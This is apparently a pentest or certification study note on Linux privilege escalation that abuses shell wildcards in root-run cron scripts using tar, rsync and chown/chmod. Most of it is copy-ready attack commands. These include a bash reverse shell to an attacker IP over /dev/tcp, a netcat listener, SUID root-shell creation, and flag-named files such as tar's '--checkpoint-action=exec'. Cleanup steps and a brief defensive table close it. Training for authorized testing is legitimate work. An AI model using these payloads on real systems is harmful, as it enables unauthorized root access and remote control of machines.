# Wildcard Abuse — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** A privileged script (often a cron job) uses a shell wildcard (`*`) with commands that accept dangerous flags, such as `tar`, `rsync`, `chown`, or `chmod`.
>
> **FLOW:** ENUMERATE → IDENTIFY WILDCARD USAGE → CREATE MALICIOUS FILES → WAIT FOR EXECUTION → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `grep -rn "tar.*\*"` → `pspy` → `ls -la` (check directory write permissions)
>
> **GOAL:** Inject arbitrary command-line arguments via filename expansion to execute code as the script's owner (usually `root`).

---

## 🎯 OBJECTIVE

Exploit shell wildcard expansion (globbing) in privileged scripts to achieve privilege escalation. When a script runs a command like `tar -zcf backup.tar.gz *`, the shell expands `*` to include *all* filenames in the directory. By creating files with names that match dangerous command flags (e.g., `--checkpoint-action=exec=sh payload.sh`), an attacker can force the privileged command to execute arbitrary code.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Monitor for processes executing with wildcards (Gold Standard)
./pspy64 -pf -i 1000

# Search for wildcard usage in common script locations
grep -rn "tar.*\*" /etc/cron* /opt/ /usr/local/ /home/ 2>/dev/null
grep -rn "rsync.*\*" /etc/cron* /opt/ /usr/local/ /home/ 2>/dev/null
grep -rn "chown.*\*" /etc/cron* /opt/ /usr/local/ /home/ 2>/dev/null
```

## Manual

### Cron & Script Analysis

```bash
# Check system crontabs for wildcard usage
cat /etc/crontab | grep "\*" | grep -v "^#"
cat /etc/cron.d/* | grep "\*" | grep -v "^#"

# Inspect suspicious scripts
cat /opt/backup.sh
# Look for: cd /var/www/html && tar -zcf /tmp/backup.tar.gz *
```

### Directory Permission Check

```bash
# Verify you have write access to the target directory
ls -la /var/www/html/
# or
test -w /target/directory && echo "WRITABLE: $(pwd)"
```

> [!CHECK]  
> **Vulnerable Command Patterns:**
> - `tar -zcf archive.tar.gz *` (Most common)
> - `rsync -av * /backup/`
> - `chown root:root *`
> - `chmod 755 *`
> 
> **Prerequisite:** You **must** have write permissions in the directory where the wildcard is evaluated.

---

# 🧭 02 — DECISION TREE

```text
                     WILDCARD SCRIPT FOUND
                          │
                          ▼
                 Do I have write access 
                 to the target directory?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              What is the command?   Move to next vector
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
       tar         rsync      chown / chmod
        │           │           │
        ▼           ▼           ▼
    Create:       Create:     Create:
    --checkpoint=1  -e sh     --reference=
    --checkpoint-   payload     /etc/passwd
    action=...      
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
        Wait for cron execution
              │
              ▼
            ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — `tar` Checkpoint Injection (Most Common)

> [!WHEN]  
> A privileged script uses `tar` with a wildcard (e.g., `tar -zcf backup.tar.gz *`).

### MECHANISM
The shell expands `*` to all files. If files named `--checkpoint=1` and `--checkpoint-action=exec=sh root.sh` exist, `tar` interprets them as arguments, executing `root.sh` as root.

### EXPLOIT

```bash
# 1. Navigate to the writable target directory
cd /var/www/html

# 2. Create the malicious payload script
echo 'bash -i >& /dev/tcp/10.10.14.55/443 0>&1' > root.sh
# Alternative: echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > root.sh

# 3. Create the argument injection files (use 'touch' and '--' to prevent shell flag parsing)
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh root.sh'

# 4. Start listener on attacker machine
nc -lnvp 443

# 5. Wait for the cron job to execute
```

---

## Attack Vector 2 — `rsync` `-e` Flag Injection

> [!WHEN]  
> A privileged script uses `rsync` with a wildcard (e.g., `rsync -av * /backup/`).

### MECHANISM
The `-e` flag in `rsync` specifies the remote shell to use. A file named `-e sh payload.sh` will be passed as an argument.

### EXPLOIT

```bash
# 1. Navigate to the writable target directory
cd /opt/data

# 2. Create the payload script
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > payload.sh

# 3. Create the argument injection file
touch -- '-e sh payload.sh'

# 4. Wait for execution, then:
/tmp/rootbash -p
```

---

## Attack Vector 3 — `chown` / `chmod` `--reference` Injection

> [!WHEN]  
> A privileged script uses `chown` or `chmod` with a wildcard (e.g., `chown root:root *`).

### MECHANISM
The `--reference` flag tells `chown`/`chmod` to use the permissions/ownership of a specified file. By creating a file named `--reference=/etc/shadow`, you can make the wildcard target match the permissions of `/etc/shadow`.

### EXPLOIT

```bash
# 1. Navigate to the writable target directory
cd /tmp/backup

# 2. Create a file you want to manipulate (or target an existing one)
touch my_file.txt

# 3. Create the argument injection file
touch -- '--reference=/etc/shadow'

# 4. When 'chown root:root *' runs, it executes:
# chown root:root --reference=/etc/shadow my_file.txt
# (This makes my_file.txt owned by root, or if chmod, matches shadow's perms)
```
*(Note: This vector is less reliable for direct RCE but excellent for privilege manipulation or overwriting protections).*

---

# 🧪 04 — VERIFICATION

After the cron interval passes:

```bash
# For reverse shell
# Check listener for incoming root connection

# For SUID binary
ls -la /tmp/rootbash
/tmp/rootbash -p

# For sudoers injection
sudo -l
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove all injected files to restore the directory to its original state and prevent repeated, noisy executions.

### Remove Injection Files

```bash
# Navigate to the target directory
cd /var/www/html

# Remove the payload script
rm root.sh

# Remove the argument injection files (use '--' to prevent rm from parsing them as flags)
rm -- '--checkpoint=1'
rm -- '--checkpoint-action=exec=sh root.sh'
rm -- '-e sh payload.sh'  # If rsync was used
rm -- '--reference=/etc/shadow' # If chown/chmod was used
```

### Verify Cleanup

```bash
ls -la
# Ensure no malicious files or strangely named files remain
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WILDCARD ABUSE
│
├── Privileged script uses '*' (tar, rsync, chown)?
│      └── YES → Do I have write access to that directory?
│
├── Command is 'tar'?
│      └── YES → touch -- '--checkpoint=1' && touch -- '--checkpoint-action=exec=sh payload.sh'
│
├── Command is 'rsync'?
│      └── YES → touch -- '-e sh payload.sh'
│
├── Command is 'chown' / 'chmod'?
│      └── YES → touch -- '--reference=/etc/passwd'
│
└── Execution triggered?
       └── YES → Verify root → Delete injected files
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find wildcard usage|`grep -rn "tar.*\*" /etc/cron* /opt/ /home/ 2>/dev/null`|
|Monitor execution|`./pspy64 -pf -i 1000`|
|Check dir write access|`test -w /target/dir && echo "WRITABLE"`|
|Tar payload script|`echo 'bash -i >& /dev/tcp/IP/PORT 0>&1' > root.sh`|
|Tar checkpoint 1|`touch -- '--checkpoint=1'`|
|Tar checkpoint action|`touch -- '--checkpoint-action=exec=sh root.sh'`|
|Rsync injection|`touch -- '-e sh payload.sh'`|
|Chown injection|`touch -- '--reference=/etc/shadow'`|
|Clean up tar files|`rm -- '--checkpoint=1'; rm -- '--checkpoint-action=exec=sh root.sh'`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|`tar` Checkpoint Abuse|Audit logs showing `tar` executing with `--checkpoint` flags|Avoid wildcards in scripts; use explicit file lists or `find` with `-exec`|
|`rsync` `-e` Abuse|Process monitoring showing `rsync` with `-e` and unexpected shells|Sanitize inputs, avoid wildcards, restrict `rsync` environments|
|Writable Backup Dirs|FIM alerts on new file creation in `/var/www` or `/opt`|Restrict directory permissions (`chmod 750`), separate backup staging areas|
|Repeated Payload Execution|Multiple identical reverse shells or cron errors|Use conditional payloads during pentests; clean up immediately after|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the script uses a wildcard."**
> 
> The vulnerability is **the combination of a wildcard expanding into filenames, a command that interprets those filenames as flags, and attacker write access to that directory.**

> [!TLDR]  
> **1. Find wildcard command → 2. Verify directory is writable → 3. Create payload script → 4. Create flag-named files (`touch -- '--flag'`) → 5. Wait for execution → 6. Verify root → 7. Delete injected files.**

> [!WARNING]  
> **Always use `--` when creating or deleting these files.** For example, `touch -- '--checkpoint=1'`. Without `--`, the `touch` or `rm` command will interpret the filename as a command-line flag and fail or behave unexpectedly.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

